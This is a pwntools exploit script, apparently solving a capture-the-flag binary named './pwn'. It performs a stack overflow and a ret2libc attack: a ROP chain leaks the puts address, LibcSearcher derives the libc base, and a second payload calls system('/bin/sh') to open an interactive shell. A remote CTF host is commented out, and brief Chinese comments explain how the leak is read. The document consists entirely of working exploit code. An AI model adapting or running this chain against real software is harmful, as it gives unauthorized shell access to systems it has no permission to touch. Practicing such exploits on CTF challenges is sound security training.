from pwn import *
from  LibcSearcher import *
context(os='linux',arch='amd64',log_level='debug')

p=process('./pwn')
#p=remote('124.223.158.81',28104)

elf=ELF('./pwn')

pop_rdi_ret=0x4006e3
main_addr=0x40061f
#elf.symbols['main']
ret=0x4004c6

plt_addr=elf.plt['puts']
got_addr=elf.got['puts']

payload=b'a'*(0x14)+p64(pop_rdi_ret)+p64(got_addr)+p64(plt_addr)+p64(main_addr)

p.sendline(payload)
puts_addr=u64(p.recvuntil(b"\x7f")[-6:].ljust(8,b'\x00'))
print(hex(puts_addr))

# 发送第1阶段 leak payload
#p.sendline(payload)
# 1) 先消费回显的那一行（多数二进制会回显你的输入并换行）
#p.recvline(timeout=0.5)   # 如果回显不换行，改用 recv(timeout=...) 或者 recvn(len_of_echo)
# 2) 直接读取 6 字节作为泄露（常见做法）
#leak6 = p.recvn(6, timeout=1)    # 读取 6 字节
#puts_addr = u64(leak6.ljust(8, b'\x00'))
#log.info("leaked puts: " + hex(puts_addr))

libc=LibcSearcher('puts',puts_addr)

libc_base=puts_addr-libc.dump('puts')
system_addr=libc_base+libc.dump('system')
_bin_sh_addr=libc_base+libc.dump('str_bin_sh')

payload=b'a'*(0x14)+p64(pop_rdi_ret)+p64(_bin_sh_addr)+p64(ret)+p64(system_addr)

p.sendline(payload)

p.interactive()









